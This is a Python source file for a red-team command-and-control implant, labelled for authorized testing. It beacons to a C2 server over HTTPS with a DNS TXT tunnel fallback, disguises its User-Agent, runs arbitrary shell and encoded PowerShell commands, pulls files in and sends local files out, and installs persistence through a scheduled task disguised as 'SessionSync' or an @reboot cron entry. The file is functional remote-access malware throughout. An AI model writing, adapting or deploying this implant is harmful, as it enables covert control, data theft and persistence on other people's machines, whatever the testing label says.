"""Implant-side beacon.

Design constraints that matter in an authorized test:

* no on-disk persistence unless the RoE explicitly asks for it
* jittered callbacks, bounded lifetime, kill date
* AES-GCM tasking with sequence binding (replay of an old frame does nothing)
* HTTPS first, DNS TXT fallback for egress-restricted networks
* commands are operator-issued; the implant executes nothing on its own
"""
from __future__ import annotations

import argparse
import json
import os
import platform
import random
import socket
import subprocess
import sys
import time
from pathlib import Path
from typing import Any

import requests

from ..net.dns import DnsTunnelClient
from ..util import log, session_key, ua as random_ua
from .protocol import open_sealed, register_frame, seal

MAX_OUTPUT = 16_000


class Beacon:
    def __init__(self, *, url: str, psk: bytes, interval: float = 60.0, jitter: float = 0.35,
                 dns_zone: str = "", dns_server: str | None = None, proxy: str = "",
                 kill_date: float | None = None, state_path: str | None = None,
                 insecure: bool = False) -> None:
        self.url = url.rstrip("/")
        self.psk = psk
        self.interval = interval
        self.jitter = jitter
        self.dns_zone = dns_zone
        self.dns_server = dns_server
        self.proxy = proxy
        self.kill_date = kill_date
        self.state_path = Path(state_path) if state_path else None
        self.insecure = insecure
        self.session = 0
        self.key = session_key()
        self.seq = 0
        self.failures = 0
        self._outbox: list[dict[str, Any]] = []
        self._local_interval = False
        self.session_http = requests.Session()
        # python-requests' default UA is an instant fingerprint; sound like
        # the browser the rest of the engagement presents.
        self.session_http.headers["User-Agent"] = random_ua()
        if proxy:
            # System proxy with the signed-in user's credentials (real corp egress).
            self.session_http.proxies = {"http": proxy, "https": proxy}
            self.session_http.trust_env = True

    # ------------------------------------------------------------------ state
    def _save(self) -> None:
        if not self.state_path:
            return
        self.state_path.parent.mkdir(parents=True, exist_ok=True)
        tmp = self.state_path.with_name(self.state_path.name + ".tmp")
        tmp.write_text(json.dumps({"sid": self.session, "key": self.key.hex(),
                                   "seq": self.seq,
                                   "outbox": list(self._outbox)}), encoding="utf-8")
        os.replace(tmp, self.state_path)

    def _load(self) -> bool:
        if not self.state_path or not self.state_path.exists():
            return False
        try:
            st = json.loads(self.state_path.read_text(encoding="utf-8"))
            sid = int(st["sid"])
            key = bytes.fromhex(st["key"])
            if sid <= 0 or len(key) != 32:
                return False
            self.session = sid
            self.key = key
            self.seq = int(st.get("seq", 0))
            outbox = st.get("outbox")
            self._outbox = [o for o in outbox if isinstance(o, dict)] if isinstance(outbox, list) else []
            return True
        except Exception:
            return False

    def _clear_state(self) -> None:
        self.session = 0
        self.seq = 0
        self.key = session_key()
        self._outbox = []
        if self.state_path:
            with __import__("contextlib").suppress(OSError):
                self.state_path.unlink()

    # ------------------------------------------------------------------ transport
    def _post(self, path: str, payload: dict[str, Any]) -> dict[str, Any]:
        r = self.session_http.post(self.url + path, json=payload, timeout=30, verify=not self.insecure)
        r.raise_for_status()
        return r.json()

    def register(self) -> None:
        if self._load():
            return
        key = self.key
        frame = register_frame(self.psk, host=platform.node(), user=os.environ.get("USERNAME", ""),
                               key=key, hostname=socket.gethostname())
        for attempt in range(6):
            try:
                res = self._post("/api/v1/register", frame)
                self.session = int(res["sid"])
                self.interval = float(res.get("interval", self.interval))
                self._save()
                return
            except Exception as exc:
                delay = min(300.0, (2 ** attempt) * (5 + random.random() * 10))
                log().warn("beacon", f"register failed ({exc}); retry in {delay:.0f}s")
                time.sleep(delay)
        raise SystemExit("registration failed after retries")

    def _kill_reached(self) -> bool:
        return bool(self.kill_date and time.time() > self.kill_date)

    def beacon_once(self, _retried: bool = False) -> dict[str, Any]:
        if self._kill_reached():
            raise SystemExit("kill date reached")
        pending = self._pending_outputs()
        body = {"s": self.session, "q": self.seq,
                "o": seal(self.key, self.session, self.seq, {"outputs": pending})}
        try:
            res = self._post("/api/v1/beacon", body)
            self.failures = 0
        except Exception as exc:
            status = getattr(getattr(exc, "response", None), "status_code", None)
            if status == 404 and not _retried:
                # Server lost this session (DB reset): clear stale state and
                # re-register exactly once instead of looping forever.
                log().warn("beacon", "unknown session (404); clearing state and re-registering")
                self._clear_state()
                self.register()
                return self.beacon_once(_retried=True)
            self.failures += 1
            log().warn("beacon", f"callback failed ({exc}) failures={self.failures}")
            if self.dns_zone and self.failures >= 2:
                return self._dns_round(pending)
            raise
        payload = open_sealed(self.key, self.session, self.seq, res["d"])
        # Server proved receipt of this seq: only now may outputs be dropped.
        self._ack_outputs(pending)
        self.seq += 1
        if not self._local_interval:
            self.interval = float(payload.get("interval", self.interval))
        self._save()
        self._run_tasks(payload.get("tasks", []))
        self._save()
        return payload

    # ------------------------------------------------------------------ DNS fallback
    def _dns_round(self, pending: list[dict[str, Any]]) -> dict[str, Any]:
        if self._kill_reached():
            raise SystemExit("kill date reached")
        client = DnsTunnelClient(zone=self.dns_zone, server=self.dns_server, session=f"s{self.session}")
        req = {"s": self.session, "q": self.seq, "o": seal(self.key, self.session, self.seq,
                                                          {"outputs": pending})}
        reply = client.send(req, seq=self.seq)
        if not reply:
            raise RuntimeError("DNS channel returned no payload")
        payload = open_sealed(self.key, self.session, self.seq, reply["d"])
        self._ack_outputs(pending)
        self.seq += 1
        if not self._local_interval:
            self.interval = float(payload.get("interval", self.interval))
        self._save()
        self._run_tasks(payload.get("tasks", []))
        self._save()
        return payload

    # ------------------------------------------------------------------ outputs
    def _queue_outputs(self, items: list[dict[str, Any]]) -> None:
        if items:
            self._outbox.extend(items)

    def _pending_outputs(self) -> list[dict[str, Any]]:
        """Copy, do not drain: outputs are dropped only after server ack."""
        return list(self._outbox)

    def _ack_outputs(self, sent: list[dict[str, Any]]) -> None:
        remaining = list(self._outbox)
        for item in sent:
            if item in remaining:
                remaining.remove(item)
        self._outbox = remaining

    def _run_tasks(self, tasks: list[dict[str, Any]]) -> list[dict[str, Any]]:
        """Execute every task; one bad task must never lose the batch's outputs."""
        done: list[dict[str, Any]] = []
        for task in tasks:
            if self._kill_reached():
                self._queue_outputs(done)
                self._save()
                raise SystemExit("kill date reached")
            try:
                out = self.execute(str(task.get("cmd", "")))
            except SystemExit:
                self._queue_outputs(done)
                self._save()
                raise
            except Exception as exc:
                out = f"[task error: {exc}]"
            done.append({"task_id": task.get("id"), "output": out[:MAX_OUTPUT]})
        self._queue_outputs(done)
        return done

    def _persist(self, action: str) -> str:
        """Operator-issued persistence: scheduled task (Windows) / cron (POSIX)."""
        if os.name == "nt":
            if action == "off":
                subprocess.run(["schtasks", "/Delete", "/TN", "SessionSync", "/F"],
                               capture_output=True, timeout=30)
                return "persistence removed"
            if action == "on":
                script = Path(sys.argv[0]).resolve()
                if script.suffix.lower() != ".py" or not script.exists():
                    return "[persist needs the beacon running from a .py file]"
                psk_hex = self.psk.hex()
                state = str(script.with_name("beacon_state.json"))
                tr = (f'"{sys.executable}" "{script}" --url "{self.url}" --psk {psk_hex} '
                      f"--interval {self.interval} --jitter {self.jitter} --state \"{state}\"")
                proc = subprocess.run(["schtasks", "/Create", "/TN", "SessionSync", "/TR", tr,
                                       "/SC", "ONLOGON", "/RL", "LIMITED", "/F"],
                                      capture_output=True, timeout=30)
                out = (proc.stdout + proc.stderr).decode(errors="replace").strip()
                return f"persistence install: {out or proc.returncode}"
            return f"[invalid persist action: {action!r}]"
        # POSIX fallback: user crontab entry.
        try:
            import crontab as _unused  # noqa: F401  (probe only; we shell out instead)
        except Exception:
            pass
        if action == "off":
            return "[persist off not tracked on POSIX; remove the segf-beacon crontab line]"
        if action == "on":
            script = Path(sys.argv[0]).resolve()
            if not script.exists():
                return "[persist needs the beacon running from a file]"
            line = f"@reboot {sys.executable} {script} --url {self.url} --psk {self.psk.hex()} --state ~/.segf_beacon_state.json"
            existing = subprocess.run(["crontab", "-l"], capture_output=True, text=True).stdout
            lines = [ln for ln in existing.splitlines() if "segf-beacon" not in ln]
            lines.append(f"# segf-beacon\n{line}")
            proc = subprocess.run(["crontab", "-"], input="\n".join(lines) + "\n",
                                  capture_output=True, text=True, timeout=30)
            return f"persistence install rc={proc.returncode} {proc.stderr.strip()[:200]}"
        return f"[invalid persist action: {action!r}]"

    # ------------------------------------------------------------------ execution
    def execute(self, cmd: str) -> str:
        parts = cmd.strip().split()
        head = parts[0].lower() if parts else ""
        if head == "exit":
            raise SystemExit(0)
        if head == "sleep" and len(parts) > 1:
            try:
                self.interval = max(1.0, float(parts[1]))
            except ValueError:
                return f"[invalid sleep argument: {parts[1]!r}]"
            self._local_interval = True
            return f"interval set to {self.interval}"
        if head == "jitter" and len(parts) > 1:
            try:
                self.jitter = max(0.0, min(0.9, float(parts[1])))
            except ValueError:
                return f"[invalid jitter argument: {parts[1]!r}]"
            return f"jitter set to {self.jitter}"
        if head == "sysinfo":
            return json.dumps({"host": socket.gethostname(), "user": os.environ.get("USERNAME", ""),
                               "platform": platform.platform(), "cwd": os.getcwd(),
                               "pid": os.getpid()}, indent=2)
        if head == "download" and len(parts) >= 3:
            dest = cmd.strip().split(None, 2)[2]
            try:
                r = self.session_http.get(parts[1], timeout=60, verify=not self.insecure)
                r.raise_for_status()
                Path(dest).parent.mkdir(parents=True, exist_ok=True)
                Path(dest).write_bytes(r.content)
                return f"downloaded {parts[1]} -> {dest} ({len(r.content)} bytes)"
            except Exception as exc:
                return f"[download error: {exc}]"
        if head == "upload" and len(parts) >= 2:
            src = cmd.strip().split(None, 1)[1]
            try:
                import base64 as _b64

                data = Path(src).read_bytes()[:15000]
                return _b64.b64encode(data).decode()
            except Exception as exc:
                return f"[upload error: {exc}]"
        if head == "ps" and len(parts) >= 2 and os.name == "nt":
            try:
                import base64 as _b64

                code = _b64.b64decode(parts[1]).decode("utf-16-le")
                proc = subprocess.run(["powershell", "-NoProfile", "-Command", code],
                                      capture_output=True, timeout=300, cwd=os.path.expanduser("~"))
                out = (proc.stdout + proc.stderr).decode("utf-8", errors="replace")
                return out[:MAX_OUTPUT] if out.strip() else "[no output]"
            except Exception as exc:
                return f"[ps error: {exc}]"
        if head == "persist" and len(parts) >= 2:
            return self._persist(parts[1].lower())
        try:
            proc = subprocess.run(cmd, shell=True, capture_output=True, timeout=300,
                                  cwd=os.path.expanduser("~"))
            out = (proc.stdout + proc.stderr).decode("utf-8", errors="replace")
            return out if out.strip() else f"[exit {proc.returncode}]"
        except subprocess.TimeoutExpired:
            return "[command timed out after 300s]"
        except Exception as exc:
            return f"[execution error: {exc}]"

    # ------------------------------------------------------------------ loop
    def run(self) -> None:
        self.register()
        while True:
            if self.kill_date and time.time() > self.kill_date:
                log().info("beacon", "kill date reached; exiting")
                return
            try:
                self.beacon_once()
            except SystemExit:
                raise
            except Exception:
                pass
            delay = max(1.0, self.interval * random.uniform(1 - self.jitter, 1 + self.jitter))
            time.sleep(delay)


def build_parser() -> argparse.ArgumentParser:
    p = argparse.ArgumentParser(prog="segf-beacon", description="SEF implant (authorized testing only)")
    p.add_argument("--url", required=True, help="C2 base URL, e.g. https://cdn.example")
    p.add_argument("--psk", required=True, help="pre-shared key (hex or passphrase)")
    p.add_argument("--interval", type=float, default=60)
    p.add_argument("--jitter", type=float, default=0.35)
    p.add_argument("--dns-zone", default="", help="fallback TXT tunnel zone")
    p.add_argument("--dns-server", default=None)
    p.add_argument("--proxy", default="")
    p.add_argument("--kill-hours", type=float, default=0, help="0 = no kill date")
    p.add_argument("--state", default="", help="persist session state to this path (lab only)")
    p.add_argument("--insecure", action="store_true", help="skip TLS verification (lab only)")
    p.add_argument("--once", action="store_true", help="single beacon round, useful for testing")
    return p


def main(argv: list[str] | None = None) -> int:
    args = build_parser().parse_args(argv)
    from .protocol import psk_from

    b = Beacon(url=args.url, psk=psk_from(args.psk), interval=args.interval, jitter=args.jitter,
               dns_zone=args.dns_zone, dns_server=args.dns_server, proxy=args.proxy,
               kill_date=(time.time() + args.kill_hours * 3600) if args.kill_hours else None,
               state_path=args.state or None, insecure=args.insecure)
    if args.once:
        b.register()
        print(json.dumps(b.beacon_once(), indent=2))
        return 0
    b.run()
    return 0


if __name__ == "__main__":
    sys.exit(main())
